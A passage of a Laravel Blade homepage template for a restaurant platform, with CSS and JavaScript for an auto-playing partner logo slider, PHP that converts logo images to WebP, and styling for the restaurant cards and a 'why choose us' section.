            max-width: 1400px;
            margin: 0 auto;
            padding: 60px 20px 70px;
            background: linear-gradient(145deg, #ffffff 0%, #fef9f0 100%);
            border-radius: 48px;
            box-shadow: 0 30px 60px rgba(0, 0, 0, 0.06), 0 10px 30px rgba(244, 163, 0, 0.08);
            overflow: hidden;
        }

        .premium-partner-slider::before {
            content: "";
            position: absolute;
            top: -60px;
            left: -60px;
            width: 220px;
            height: 220px;
            background: radial-gradient(circle, rgba(244, 163, 0, 0.06) 0%, transparent 70%);
            border-radius: 50%;
            z-index: 0;
            animation: floatBadge 12s ease-in-out infinite;
        }

        .premium-partner-slider::after {
            content: "";
            position: absolute;
            bottom: -40px;
            right: -40px;
            width: 200px;
            height: 200px;
            background: radial-gradient(circle, rgba(109, 190, 69, 0.07) 0%, transparent 70%);
            border-radius: 50%;
            z-index: 0;
            animation: floatBadge 15s ease-in-out infinite reverse;
        }

        @keyframes floatBadge {
            0%, 100% { transform: translate(0, 0) scale(1); }
            33% { transform: translate(25px, -20px) scale(1.05); }
            66% { transform: translate(-15px, 25px) scale(0.96); }
        }

        .partner-header {
            text-align: center;
            margin-bottom: 50px;
            position: relative;
            z-index: 2;
        }

        .partner-badge {
            display: inline-block;
            background: rgba(255, 255, 255, 0.8);
            backdrop-filter: blur(6px);
            border: 1px solid rgba(244, 163, 0, 0.25);
            color: #c47d00;
            font-weight: 600;
            font-size: 13px;
            letter-spacing: 2.8px;
            text-transform: uppercase;
            padding: 10px 28px;
            border-radius: 40px;
            margin-bottom: 18px;
            box-shadow: 0 4px 15px rgba(244, 163, 0, 0.08);
        }

        .partner-header h2 {
            font-size: 42px;
            font-weight: 700;
            color: #0f0f0f;
            margin-bottom: 8px;
            letter-spacing: -0.5px;
        }

        .partner-header h2 span {
            background: linear-gradient(135deg, #F4A300, #e59400);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }

        .partner-header p {
            color: #666;
            font-size: 16px;
            max-width: 500px;
            margin: 0 auto;
            line-height: 1.6;
        }

        .slider-outer {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 25px;
            position: relative;
            z-index: 2;
            max-width: 1200px;
            margin: 0 auto;
        }

        .slider-viewport {
            width: 100%;
            overflow: hidden;
            border-radius: 28px;
            background: rgba(255, 255, 255, 0.6);
            backdrop-filter: blur(10px);
            box-shadow: inset 0 0 20px rgba(0,0,0,0.02), 0 12px 35px rgba(0,0,0,0.04);
            padding: 15px 5px;
        }

        .logo-track {
            display: flex;
            gap: 35px;
            transition: transform 0.55s cubic-bezier(0.22, 1, 0.36, 1);
            will-change: transform;
            transform-style: preserve-3d;
        }

        .logo-card {
            flex: 0 0 240px;
            height: 150px;
            background: #ffffff;
            border-radius: 24px;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 18px;
            transition: all 0.4s cubic-bezier(0.23, 1, 0.32, 1);
            transform: rotateY(-6deg) translateZ(0);
            box-shadow: 0 12px 28px rgba(0,0,0,0.07), 0 2px 8px rgba(244,163,0,0.05);
            border: 1px solid rgba(244,163,0,0.1);
            position: relative;
            overflow: hidden;
            backdrop-filter: blur(2px);
        }

        .logo-card::before {
            content: "";
            position: absolute;
            inset: 0;
            border-radius: 24px;
            padding: 2px;
            background: linear-gradient(135deg, rgba(244,163,0,0.4), rgba(109,190,69,0.4), rgba(229,57,53,0.3));
            -webkit-mask: linear-gradient(#fff 0 0) content-box, linear-gradient(#fff 0 0);
            mask-composite: exclude;
            -webkit-mask-composite: xor;
            pointer-events: none;
        }

        .logo-card:hover {
            transform: rotateY(0deg) scale(1.05) translateY(-8px);
            box-shadow: 0 28px 45px rgba(244,163,0,0.18), 0 8px 20px rgba(0,0,0,0.1);
            border-color: rgba(244,163,0,0.25);
        }

        .logo-card img {
            width: 400px;
            height: auto;
            max-height: 90px;
            object-fit: contain;
            filter: grayscale(0.15) brightness(0.98);
            transition: filter 0.35s, transform 0.35s;
            pointer-events: none;
        }

        .logo-card:hover img {
            filter: grayscale(0) brightness(1.03);
            transform: scale(1.04);
        }

        .nav-btn {
            background: #fff;
            border: 1px solid rgba(0,0,0,0.08);
            width: 52px;
            height: 52px;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 20px;
            cursor: pointer;
            transition: all 0.3s ease;
            box-shadow: 0 10px 20px rgba(0,0,0,0.06);
            color: #F4A300;
            background: #ffffff;
            backdrop-filter: blur(5px);
            flex-shrink: 0;
            z-index: 5;
        }

        .nav-btn:hover {
            background: #F4A300;
            color: #fff;
            border-color: #F4A300;
            box-shadow: 0 14px 28px rgba(244,163,0,0.3);
            transform: scale(1.07);
        }

        .nav-btn:active {
            transform: scale(0.96);
        }

        .auto-indicator {
            text-align: center;
            margin-top: 30px;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            font-size: 12px;
            color: #999;
            font-weight: 500;
            letter-spacing: 0.5px;
        }

        .dot {
            width: 8px;
            height: 8px;
            border-radius: 50%;
            background: #ddd;
            transition: 0.3s;
        }
        .dot.active {
            background: #F4A300;
            width: 24px;
            border-radius: 20px;
        }

        @media (max-width: 992px) {
            .logo-card {
                flex: 0 0 200px;
                height: 130px;
            }
            .partner-header h2 {
                font-size: 34px;
            }
        }

        @media (max-width: 768px) {
            .logo-card {
                flex: 0 0 170px;
                height: 120px;
                border-radius: 18px;
            }
            .logo-track {
                gap: 25px;
            }
            .nav-btn {
                width: 42px;
                height: 42px;
                font-size: 16px;
            }
            .slider-outer {
                gap: 12px;
            }
            .partner-header h2 {
                font-size: 28px;
            }
        }

        @media (max-width: 480px) {
            .logo-card {
                flex: 0 0 150px;
                height: 110px;
                padding: 10px;
            }
            .logo-card img {
                max-height: 70px;
            }
            .logo-track {
                gap: 18px;
            }
            .premium-partner-slider {
                padding: 40px 10px 50px;
                border-radius: 32px;
            }
        }
    </style>

    <div class="premium-partner-slider">
        <div class="partner-header">
            <div class="partner-badge">🍽️ Trusted Network</div>
            <h2>Our <span>Beloved Partners</span></h2>
            <p>We team up with the finest restaurants & food brands to bring you exceptional quality.</p>
        </div>

        <div class="slider-outer">
            <button class="nav-btn" id="prevBtn" aria-label="Previous partners">❮</button>

            <div class="slider-viewport" id="sliderViewport">
                <div class="logo-track" id="logoTrack">
                    {{-- ========== BACKEND: READ LOGOS FROM FOLDER ========== --}}
                    @php
                        // images/logos is the only folder to manage (add/replace/delete logos there).
                        // For each logo a small WebP copy is kept in images/logos-optimized and
                        // (re)created automatically when the original is new or has changed.
                        // If that fails (e.g. no GD/WebP), the original file is shown.
                        $dir = public_path('images/logos');
                        $optDir = public_path('images/logos-optimized');
                        $optimizedLogoUrl = function ($file) use ($optDir) {
                            $src = $file->getPathname();
                            $target = $optDir . '/' . pathinfo($file->getFilename(), PATHINFO_FILENAME) . '.webp';
                            if (!is_file($target) || filemtime($target) < filemtime($src)) {
                                if (!function_exists('imagewebp')) return null;
                                if (!is_dir($optDir) && !@mkdir($optDir, 0755, true)) return null;
                                $img = @imagecreatefromstring((string) @file_get_contents($src));
                                if (!$img) return null;
                                $w = imagesx($img); $h = imagesy($img);
                                $scale = min(1, 480 / $w, 180 / $h);
                                $nw = max(1, (int) round($w * $scale)); $nh = max(1, (int) round($h * $scale));
                                $out = imagecreatetruecolor($nw, $nh);
                                imagealphablending($out, false); imagesavealpha($out, true);
                                imagecopyresampled($out, $img, 0, 0, 0, 0, $nw, $nh, $w, $h);
                                $ok = @imagewebp($out, $target, 80);
                                imagedestroy($img); imagedestroy($out);
                                if (!$ok) return null;
                            }
                            return asset('images/logos-optimized/' . rawurlencode(basename($target))) . '?v=' . filemtime($target);
                        };
                        if (File::isDirectory($dir)) {
                            $files = File::files($dir);
                            foreach ($files as $file) {
                                $imgName = $file->getFilename();
                                $url = $optimizedLogoUrl($file) ?? asset('images/logos/' . rawurlencode($imgName));
                                // real pixel size of the file that is shown -> width/height attrs (avoids layout shift)
                                $shownPath = str_contains($url, 'logos-optimized')
                                    ? $optDir . '/' . pathinfo($imgName, PATHINFO_FILENAME) . '.webp'
                                    : $file->getPathname();
                                $size = @getimagesize($shownPath);
                                $sizeAttr = $size ? ' width="' . $size[0] . '" height="' . $size[1] . '"' : '';
                                echo '<div class="logo-card">
                                        <img src="'.$url.'" alt="Partner Logo" loading="lazy" decoding="async"'.$sizeAttr.'>
                                      </div>';
                            }
                        } else {
                            echo '<div class="logo-card" style="display:flex; align-items:center; justify-content:center; color:#e53935; font-weight:500;">
                                    <span>📁 Folder <strong>images/logos</strong> not found</span>
                                  </div>';
                        }
                    @endphp
                </div>
            </div>

            <button class="nav-btn" id="nextBtn" aria-label="Next partners">❯</button>
        </div>

        <div class="auto-indicator" id="autoIndicator">
            <span class="dot active"></span>
            <span class="dot"></span>
            <span class="dot"></span>
            <span class="dot"></span>
        </div>
    </div>

    <script>
        (function() {
            const track = document.getElementById('logoTrack');
            const viewport = document.getElementById('sliderViewport');
            const prevBtn = document.getElementById('prevBtn');
            const nextBtn = document.getElementById('nextBtn');
            const dots = document.querySelectorAll('.dot');

            let currentIndex = 0;
            let autoPlayInterval;
            let isPaused = false;
            let cardWidth = 0;
            let gap = 35;
            let totalCards = track.children.length;

            function updateDimensions() {
                if (track.children.length === 0) return;
                const firstCard = track.children[0];
                cardWidth = firstCard.offsetWidth;
                const computedGap = parseInt(window.getComputedStyle(track).gap) || 35;
                gap = isNaN(computedGap) ? 35 : computedGap;
            }

            function getMaxIndex() {
                updateDimensions();
                const viewWidth = viewport.offsetWidth;
                const totalTrackWidth = totalCards * (cardWidth + gap) - gap;
                if (totalTrackWidth <= viewWidth) return 0;
                const maxScroll = totalTrackWidth - viewWidth;
                const step = cardWidth + gap;
                return Math.ceil(maxScroll / step);
            }

            function moveToIndex(index) {
                updateDimensions();
                const maxIdx = getMaxIndex();
                if (index < 0) index = 0;
                if (index > maxIdx) index = maxIdx;
                currentIndex = index;

                const translateX = index * (cardWidth + gap);
                track.style.transform = `translate3d(-${translateX}px, 0, 0)`;

                updateDots(index);
            }

            function updateDots(activeIndex) {
                const maxIdx = getMaxIndex();
                dots.forEach((dot, i) => {
                    dot.classList.remove('active');
                    if (i === activeIndex && activeIndex <= maxIdx) {
                        dot.classList.add('active');
                    } else if (activeIndex > maxIdx && i === maxIdx) {
                        dot.classList.add('active');
                    }
                });
            }

            function nextSlide() {
                updateDimensions();
                const maxIdx = getMaxIndex();
                if (currentIndex >= maxIdx) {
                    moveToIndex(0);
                } else {
                    moveToIndex(currentIndex + 1);
                }
            }

            function prevSlide() {
                updateDimensions();
                if (currentIndex <= 0) {
                    const maxIdx = getMaxIndex();
                    moveToIndex(maxIdx);
                } else {
                    moveToIndex(currentIndex - 1);
                }
            }

            function startAutoPlay() {
                stopAutoPlay();
                autoPlayInterval = setInterval(() => {
                    if (!isPaused && document.visibilityState === 'visible') {
                        nextSlide();
                    }
                }, 3200);
            }

            function stopAutoPlay() {
                if (autoPlayInterval) clearInterval(autoPlayInterval);
            }

            nextBtn.addEventListener('click', () => {
                nextSlide();
                resetAutoPlay();
            });
            prevBtn.addEventListener('click', () => {
                prevSlide();
                resetAutoPlay();
            });

            viewport.addEventListener('mouseenter', () => { isPaused = true; });
            viewport.addEventListener('mouseleave', () => { isPaused = false; });
            viewport.addEventListener('touchstart', () => { isPaused = true; }, {passive: true});
            viewport.addEventListener('touchend', () => { 
                setTimeout(() => { isPaused = false; }, 1500); 
            });

            function resetAutoPlay() {
                stopAutoPlay();
                startAutoPlay();
            }

            window.addEventListener('resize', () => {
                updateDimensions();
                moveToIndex(currentIndex);
            });

            window.addEventListener('load', () => {
                updateDimensions();
                moveToIndex(0);
                startAutoPlay();
            });

            window.addEventListener('beforeunload', () => stopAutoPlay());
        })();
    </script>

<!-- Automatic Partner Slider End -->
<br><br><br><br><br><br>
    <!--=========  RESTAURANT PART START ========-->
    <style>      .section-title {
            font-size: 42px;
            font-weight: 700;
            color: #0f0f0f;
            margin-bottom: 8px;
            letter-spacing: -0.5px;
        }

        .section-title span {
            background: linear-gradient(135deg, #F4A300, #e59400);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }
        
 
        </style>
    @if (!blank($bestSellingRestaurants))
    <!--<section class="restaurant section-gap-66">-->
    <!--<div class="container">-->
    <!--    <h2 class="section-title borderd">Most <span>Visited Restaurants</span></h2>-->
    <!--    <div class="row">-->
    <!--        @foreach ($bestSellingRestaurants as $restaurant)-->
    <!--            <div class="col-12 col-sm-6 col-md-4 col-lg-3 mb-4 d-flex">-->
    <!--                <a href="{{ route('restaurant.show', [$restaurant]) }}" class="restaurant-card w-100">-->
    <!--                    <figure class="figure position-relative">-->
    <!--                        <img class="bestSellingRestaurantsImage" src="{{$restaurant->image}}" alt="{{ $restaurant->name }}" loading="lazy">-->
    <!--                        @if (isset($vouchers) && array_key_exists($restaurant->id, $vouchers))-->
    <!--                            <span class="coupon-label"> {{ __('frontend.voucher') }} {{ $vouchers[$restaurant->id] }} </span>-->
    <!--                        @endif-->
    <!--                    </figure>-->

    <!--                    <div class="content">-->
                            <!-- Full name with wrapping -->
    <!--                        <h4 style="white-space: normal; word-wrap: break-word; overflow-wrap: break-word;">-->
    <!--                            {{ $restaurant->name }}-->
    <!--                        </h4>-->
                            
    <!--                        <div class="ratings">-->
    <!--                            @php $ratingData = $restaurant->avgRating($restaurant->id); @endphp-->
    <!--                            @for ($i = 0; $i < 5; $i++)-->
    <!--                                @if ($i < $ratingData['avgRating'])-->
    <!--                                    <svg class="active" width="14" height="14" viewBox="0 0 14 14" fill="none" xmlns="http://www.w3.org/2000/svg">-->
    <!--                                        <path d="M5.97191 1.37497C6.4383 0.599986 7.56186 0.599985 8.02825 1.37497L9.15178 3.24189C9.31933 3.5203 9.59263 3.71886 9.90919 3.79218L12.0319 4.28381C12.9131 4.48789 13.2603 5.55646 12.6674 6.23951L11.239 7.88495C11.026 8.13034 10.9216 8.45162 10.9497 8.77535L11.1381 10.9461C11.2163 11.8472 10.3073 12.5076 9.47449 12.1548L7.46819 11.3048C7.16899 11.1781 6.83117 11.1781 6.53197 11.3048L4.52568 12.1548C3.69283 12.5076 2.78386 11.8472 2.86206 10.9461L3.05045 8.77535C3.07855 8.45162 2.97416 8.13034 2.76115 7.88495L1.33279 6.23951C0.739863 5.55646 1.08706 4.48789 1.96824 4.28381L4.09097 3.79218C4.40753 3.71886 4.68083 3.5203 4.84838 3.24189L5.97191 1.37497Z" stroke-width="1.5" />-->
    <!--                                    </svg>-->
    <!--                                @else-->
    <!--                                    <svg width="14" height="14" viewBox="0 0 14 14" fill="none" xmlns="http://www.w3.org/2000/svg">-->
    <!--                                        <path d="M5.97191 1.37497C6.4383 0.599986 7.56186 0.599985 8.02825 1.37497L9.15178 3.24189C9.31933 3.5203 9.59263 3.71886 9.90919 3.79218L12.0319 4.28381C12.9131 4.48789 13.2603 5.55646 12.6674 6.23951L11.239 7.88495C11.026 8.13034 10.9216 8.45162 10.9497 8.77535L11.1381 10.9461C11.2163 11.8472 10.3073 12.5076 9.47449 12.1548L7.46819 11.3048C7.16899 11.1781 6.83117 11.1781 6.53197 11.3048L4.52568 12.1548C3.69283 12.5076 2.78386 11.8472 2.86206 10.9461L3.05045 8.77535C3.07855 8.45162 2.97416 8.13034 2.76115 7.88495L1.33279 6.23951C0.739863 5.55646 1.08706 4.48789 1.96824 4.28381L4.09097 3.79218C4.40753 3.71886 4.68083 3.5203 4.84838 3.24189L5.97191 1.37497Z" stroke-width="1.5" />-->
    <!--                                    </svg>-->
    <!--                                @endif-->
    <!--                            @endfor-->
    <!--                            <span>({{ $ratingData['countUser'] }}) </span>-->
    <!--                        </div>-->

                            <!--<div class="location">-->
                            <!--    <svg width="16" height="16" viewBox="0 0 16 16" fill="none" xmlns="http://www.w3.org/2000/svg">-->
                            <!--        <path d="M7.99992 8.95346C9.14867 8.95346 10.0799 8.02221 10.0799 6.87346C10.0799 5.7247 9.14867 4.79346 7.99992 4.79346C6.85117 4.79346 5.91992 5.7247 5.91992 6.87346C5.91992 8.02221 6.85117 8.95346 7.99992 8.95346Z" stroke="#1F1F39" stroke-width="1.5" />-->
                            <!--        <path d="M2.4133 5.66016C3.72664 -0.113169 12.28 -0.106502 13.5866 5.66683C14.3533 9.0535 12.2466 11.9202 10.4 13.6935C9.05997 14.9868 6.93997 14.9868 5.5933 13.6935C3.7533 11.9202 1.64664 9.04683 2.4133 5.66016Z" stroke="#1F1F39" stroke-width="1.5" />-->
                            <!--    </svg>-->
                                <!-- Full address with wrapping -->
                                <!--<span style="white-space: normal; word-wrap: break-word; overflow-wrap: break-word;">-->
                                <!--    {{ $restaurant->address }}-->
                                <!--</span>-->
                            <!--</div>-->

    <!--                        @php-->
    <!--                            $currentTime = now()->format('H:i:s');-->
    <!--                            $isOpen = ($restaurant->opening_time < $restaurant->closing_time) -->
    <!--                                ? ($currentTime >= $restaurant->opening_time && $currentTime <= $restaurant->closing_time)-->
    <!--                                : ($currentTime >= $restaurant->opening_time || $currentTime <= $restaurant->closing_time);-->
    <!--                        @endphp-->

    <!--                        @if($isOpen)-->
    <!--                            <p class="on">{{ __('frontend.open_now') }}</p>-->
    <!--                        @else-->
    <!--                            <p class="off">{{ __('frontend.close_now') }}</p>-->
    <!--                        @endif-->
                            
    <!--                        {{-- Numeric Fix: Explicitly casting to int --}}-->
    <!--                        <div class="views small text-muted">-->
    <!--                            <i class="fas fa-fire text-danger me-1"></i>-->
    <!--                            {{ number_format((int)$restaurant->view_click) }}-->
    <!--                        </div>-->
    <!--                    </div>-->
    <!--                </a>-->
    <!--            </div>-->
    <!--        @endforeach-->
    <!--    </div>-->
    <!--  <div class="cta-row">-->
    <!--            <a href="{{ route('restaurant.all') }}" class="btn-outline-premium">View All Resturant</a>-->
               
    <!--        </div>-->

        <!-- View All Button (unchanged) -->
   
    <!--</div>-->
    
    <section class="restaurant section-gap-66">
        <div class="container">
            <h2 class="section-title borderd">Most <span>Visited Restaurants</span></h2>
            <div class="row" id="home-restaurant-list">
                @include('frontend.restaurant-cards')
            </div>
            <div class="cta-row">
                <a href="{{ route('restaurant.all') }}" class="btn-outline-premium">View All Resturant</a>
            </div>
        </div>
    </section>
</section>

<style>
    /* Ensure cards have equal height and text wraps */
    .restaurant-card {
        display: flex;
        flex-direction: column;
        height: 100%;
        border-radius: 1.2rem;
        overflow: hidden;
        background: #fff;
        box-shadow: 0 10px 25px rgba(0,0,0,0.04);
        transition: transform 0.3s, box-shadow 0.3s;
        text-decoration: none;
        color: inherit;
    }

    .restaurant-card:hover {
        transform: translateY(-6px);
        box-shadow: 0 18px 35px rgba(0,0,0,0.08);
    }

   .restaurant-card figure {
        margin: 0;
        /* This ensures the image container maintains the 1600x731 ratio */
        aspect-ratio: 1600 / 731; 
        width: 100%;
        overflow: hidden;
        flex-shrink: 0;
        background: #f0f0f0; /* Placeholder color while loading */
    }

    .restaurant-card figure img {
        width: 100%;
        height: 100%;
        /* 'cover' ensures the image fills the 1600x731 space without stretching */
        object-fit: cover; 
        display: block;
        image-rendering: high-quality;
    }

    .restaurant-card .content {
        flex: 1;
        display: flex;
        flex-direction: column;
        padding: 1rem;
        background: #fff;
    }

    /* Allow long name/address to wrap naturally */
    .restaurant-card h4,
    .restaurant-card .location span {
        white-space: normal !important;
        word-wrap: break-word;
        overflow-wrap: break-word;
    }

    .location {
        display: flex;
        align-items: flex-start;
        gap: 5px;
        margin: 0.5rem 0;
    }

    .location svg {
        flex-shrink: 0;
        margin-top: 2px;
    }

    .ratings {
        display: flex;
        align-items: center;
        gap: 2px;
        margin: 0.3rem 0;
    }

    .restaurant-card .on { color: #10b981; margin-top: auto; }
    .restaurant-card .off { color: #ef4444; margin-top: auto; }

    .views {
        margin-top: 0.3rem;
    }

    /* Existing coupon/status styles untouched */
    .custom-restaurant-card { /* keep if needed */ }
    /* rest of your existing styles (like .premium-vip-btn etc.) remain as you have */
</style>
    @endif

    <style>
        :root {
            --orange: #F4A300;
            --green: #6DBE45;
            --red: #E53935;
            --dark: #0f0f0f;
            --text: #444;
            --light-bg: #fdfdfd;
            --card-bg: rgba(255, 255, 255, 0.75);
            --orange-light: #fff7e6;
            --green-light: #f2faf0;
            --red-light: #fef5f5;
            --shadow-sm: 0 4px 15px rgba(0, 0, 0, 0.06);
            --shadow-md: 0 12px 35px rgba(0, 0, 0, 0.10);
            --shadow-lg: 0 25px 55px rgba(0, 0, 0, 0.14);
            --shadow-xl: 0 35px 70px rgba(0, 0, 0, 0.18);
        }

        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: 'Poppins', sans-serif;
            background: #f9fafb;
            -webkit-font-smoothing: antialiased;
            -moz-osx-font-smoothing: grayscale;
        }

        /* ============ MAIN WHY SECTION ============ */
        .why-choose-premium {
            position: relative;
            padding: 100px 20px 110px;
            background: #fefefe;
            overflow: hidden;
            isolation: isolate;
        }

        /* --- Animated background gradient orbs --- */
        .why-choose-premium::before {
            content: "";
            position: absolute;
            top: -180px;
            left: -120px;
            width: 550px;
            height: 550px;
            background: radial-gradient(circle, rgba(244, 163, 0, 0.13) 0%, transparent 70%);
            border-radius: 50%;
            z-index: 0;
            animation: floatOrb1 14s ease-in-out infinite;
        }
        .why-choose-premium::after {
            content: "";
            position: absolute;
            bottom: -160px;
            right: -100px;
            width: 500px;
            height: 500px;
            background: radial-gradient(circle, rgba(109, 190, 69, 0.12) 0%, transparent 70%);
            border-radius: 50%;
            z-index: 0;
            animation: floatOrb2 16s ease-in-out infinite;
        }

        @keyframes floatOrb1 {
            0%,
            100% {
                transform: translate(0, 0) scale(1);
            }
            33% {
                transform: translate(40px, -30px) scale(1.08);
            }
            66% {
                transform: translate(-25px, 25px) scale(0.94);
            }
        }
        @keyframes floatOrb2 {
            0%,
            100% {
                transform: translate(0, 0) scale(1);
            }
            33% {
                transform: translate(-35px, 20px) scale(1.06);
            }
            66% {
                transform: translate(30px, -35px) scale(0.92);
            }
        }

        .why-container {
            max-width: 1250px;
            margin: 0 auto;
            position: relative;
            z-index: 2;
        }

        /* --- SECTION HEADER --- */
        .section-header {
            text-align: center;
            margin-bottom: 65px;
        }
        .section-badge {
            display: inline-block;
            background: linear-gradient(135deg, #fff7e6, #fff0d0);
            color: #c47d00;
            font-weight: 600;
            font-size: 13px;
            letter-spacing: 2.5px;
            text-transform: uppercase;
            padding: 10px 22px;
            border-radius: 50px;
            margin-bottom: 22px;
            border: 1px solid rgba(244, 163, 0, 0.25);
            backdrop-filter: blur(4px);
        }
        .section-header h2 {
            font-family: 'Playfair Display', 'Poppins', serif;
            font-size: 48px;
            font-weight: 800;
            color: #0f0f0f;
            line-height: 1.18;
            margin-bottom: 16px;
            letter-spacing: -0.5px;
        }
        .section-header h2 .highlight {
            background: linear-gradient(135deg, #F4A300, #e59400);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
            position: relative;
        }
        .section-header .subtitle {
            font-size: 17px;
            color: #666;
            font-weight: 400;
            max-width: 600px;
            margin: 0 auto;
            line-height: 1.7;
        }

        /* --- STATS ROW --- */
        .stats-row {
            display: grid;
            grid-template-columns: repeat(4, 1fr);
            gap: 30px;
            margin-bottom: 60px;
        }
        .stat-item {
            text-align: center;
            padding: 28px 18px;
            background: #fff;
            border-radius: 18px;
            box-shadow: var(--shadow-sm);
            transition: all 0.4s cubic-bezier(0.25, 0.8, 0.25, 1.2);
            position: relative;
            overflow: hidden;
            border: 1px solid transparent;
        }
        .stat-item:hover {
            transform: translateY(-8px);
            box-shadow: var(--shadow-lg);
            border-color: rgba(244, 163, 0, 0.3);
        }
        .stat-item .stat-number {
            font-size: 44px;
            font-weight: 800;
            background: linear-gradient(180deg, #F4A300 0%, #d48900 100%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
            line-height: 1;
            margin-bottom: 6px;
        }
        .stat-item .stat-label {
            font-size: 14px;
            color: #555;
            font-weight: 500;
            letter-spacing: 0.4px;
        }
        .stat-item .stat-icon-mini {
            font-size: 22px;
            margin-bottom: 8px;
            display: block;
        }

        /* --- FEATURE CARDS GRID --- */
        .feature-cards-grid {
            display: grid;
            grid-template-columns: repeat(4, 1fr);
            gap: 28px;
            margin-bottom: 65px;
        }
        .feature-card {
            background: #fff;
            border-radius: 22px;
            padding: 40px 26px 34px;
            text-align: center;
            position: relative;
            transition: all 0.45s cubic-bezier(0.23, 1, 0.32, 1);
            box-shadow: var(--shadow-sm);
            border: 1px solid rgba(0, 0, 0, 0.04);
            overflow: hidden;
            z-index: 1;
        }
        .feature-card::after {
            content: "";
            position: absolute;
            bottom: 0;
            left: 0;
            right: 0;
            height: 4px;
            background: linear-gradient(90deg, #F4A300, #6DBE45, #E53935);
            transform: scaleX(0);
            transform-origin: left;
            transition: transform 0.5s cubic-bezier(0.23, 1, 0.32, 1);
            border-radius: 0 0 22px 22px;
        }
        .feature-card:hover::after {
            transform: scaleX(1);
        }
        .feature-card:hover {
            transform: translateY(-14px);
            box-shadow: var(--shadow-xl);
            border-color: rgba(244, 163, 0, 0.2);
        }
        .feature-card .card-icon-wrap {
            width: 78px;
            height: 78px;
            border-radius: 20px;
            margin: 0 auto 20px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 36px;
            transition: all 0.4s ease;
            position: relative;
            z-index: 2;
        }
        .feature-card:nth-child(1) .card-icon-wrap {
            background: #fff7e6;
            box-shadow: 0 8px 22px rgba(244, 163, 0, 0.18);
        }
        .feature-card:nth-child(2) .card-icon-wrap {
            background: #f2faf0;
            box-shadow: 0 8px 22px rgba(109, 190, 69, 0.18);
        }
        .feature-card:nth-child(3) .card-icon-wrap {
            background: #fff0f0;
            box-shadow: 0 8px 22px rgba(229, 57, 53, 0.15);
        }
        .feature-card:nth-child(4) .card-icon-wrap {
            background: #fff7e6;
            box-shadow: 0 8px 22px rgba(244, 163, 0, 0.18);
        }
        .feature-card:hover .card-icon-wrap {
            transform: scale(1.08) rotate(-3deg);
        }
        .feature-card h3 {
            font-size: 19px;
            font-weight: 700;
            color: #111;
            margin-bottom: 10px;
            letter-spacing: -0.2px;
        }
        .feature-card p {
            font-size: 14px;
            color: #666;
            line-height: 1.7;
            margin: 0;
        }
        .feature-card .card-tag {
            display: inline-block;
            font-size: 11px;
            font-weight: 600;
            letter-spacing: 1px;
            text-transform: uppercase;
            padding: 5px 14px;
            border-radius: 30px;
            margin-top: 14px;
        }
        .feature-card:nth-child(1) .card-tag {
            background: #fff7e6;
            color: #b87300;
        }
        .feature-card:nth-child(2) .card-tag {
            background: #f2faf0;
            color: #3d7a1c;
        }
        .feature-card:nth-child(3) .card-tag {
            background: #fff0f0;
            color: #b71c1c;
        }
        .feature-card:nth-child(4) .card-tag {
            background: #fff7e6;
            color: #b87300;
        }

        /* --- TRUST STRIP --- */
        .trust-strip {
            display: flex;
            align-items: center;
            justify-content: center;
            flex-wrap: wrap;
            gap: 50px;
            padding: 38px 30px;
            background: #fafafa;
            border-radius: 20px;
            border: 1px dashed rgba(0, 0, 0, 0.08);
            margin-bottom: 60px;
        }
        .trust-item {
            display: flex;
            align-items: center;
            gap: 12px;
            font-weight: 500;
            color: #333;
            font-size: 14px;
        }
        .trust-item .trust-icon {
            font-size: 26px;
        }
        .trust-item strong {
            color: #111;
            font-weight: 700;
        }

        /* --- PROCESS STEPS --- */
        .process-steps {
            display: grid;
            grid-template-columns: repeat(4, 1fr);
            gap: 20px;
            margin-bottom: 50px;
        }
        .process-step {
            text-align: center;
            padding: 24px 16px;
            position: relative;
        }
        .process-step .step-circle {
            width: 56px;
            height: 56px;
            border-radius: 50%;
            margin: 0 auto 14px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-weight: 700;
            font-size: 20px;
            color: #fff;
            position: relative;
            z-index: 2;
            box-shadow: 0 8px 20px rgba(0, 0, 0, 0.15);
        }
        .process-step:nth-child(1) .step-circle {
            background: #F4A300;
        }
        .process-step:nth-child(2) .step-circle {
            background: #6DBE45;
        }
        .process-step:nth-child(3) .step-circle {
            background: #E53935;
        }
        .process-step:nth-child(4) .step-circle {
            background: #F4A300;
        }
        .process-step .step-label {
            font-weight: 600;
            font-size: 14px;
            color: #111;
            margin-bottom: 4px;
        }
        .process-step .step-desc {
            font-size: 12px;
            color: #777;
        }
        .process-step::after {
            content: "";
            position: absolute;
            top: 28px;
            right: -12px;
            width: 36px;
            height: 2px;
            background: #ddd;
            z-index: 0;
        }
        .process-step:last-child::after {
            display: none;
        }

        /* --- CTA ROW --- */
        .cta-row {
            text-align: center;
            margin-top: 30px;
        }
        .btn-premium {
            display: inline-block;
            padding: 16px 42px;
            background: linear-gradient(135deg, #F4A300, #e59400);
            color: #fff;
            font-weight: 700;
            font-size: 16px;
            border-radius: 50px;
            text-decoration: none;
            letter-spacing: 0.5px;
            box-shadow: 0 14px 35px rgba(244, 163, 0, 0.35);
            transition: all 0.35s ease;
            border: none;
            cursor: pointer;
        }
        .btn-premium:hover {
            transform: translateY(-4px);
            box-shadow: 0 22px 45px rgba(244, 163, 0, 0.5);
            background: linear-gradient(135deg, #e59400, #d18300);
        }
        .btn-outline-premium {
            display: inline-block;
            padding: 15px 38px;
            background: transparent;
            color: #F4A300;
            font-weight: 600;
            font-size: 15px;
            border-radius: 50px;
            text-decoration: none;
            letter-spacing: 0.4px;
            border: 2px solid #F4A300;
            margin-left: 16px;
            transition: all 0.35s ease;
            cursor: pointer;
        }
        .btn-outline-premium:hover {
            background: #F4A300;
            color: #fff;
            box-shadow: 0 10px 30px rgba(244, 163, 0, 0.3);
            transform: translateY(-3px);
        }

        /* ============ RESPONSIVE ============ */
        @media (max-width: 1100px) {
            .feature-cards-grid {
